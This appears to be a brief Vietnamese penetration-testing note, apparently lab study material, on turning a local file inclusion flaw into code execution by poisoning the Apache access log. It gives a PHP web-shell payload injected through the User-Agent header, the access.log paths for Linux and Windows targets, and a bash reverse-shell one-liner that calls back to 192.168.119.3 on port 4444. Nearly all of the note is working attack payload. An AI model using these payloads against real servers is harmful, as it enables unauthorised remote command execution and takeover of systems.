access.log

##### STEP-1: Chèn vào User-Agent
`User Agent: Mozilla 5.0 <?php echo system($_GET['cmd']); ?> `

![[a5768a72a99581707edad7a81a481e3a-cwa_lfi_modfirstreqcom.png]]
##### STEP-2: Làm gần như ảnh
/var/log/apache2/access.log (Target : kali)
/xampp/apache/logs/access.log (Target : win)
![[a6f91e6dc8a0cfedb50d28494a37ed84-cwa_lfi_pscommandcom.png]]##### STEP-3: chèn payload sau đó URL Encode
`bash -c "bash -i >& /dev/tcp/192.168.119.3/4444 0>&1"`
![[d7728c42ad79d831f94c22e4d11e5de1-cwa_lfi_bashrevcom.png]]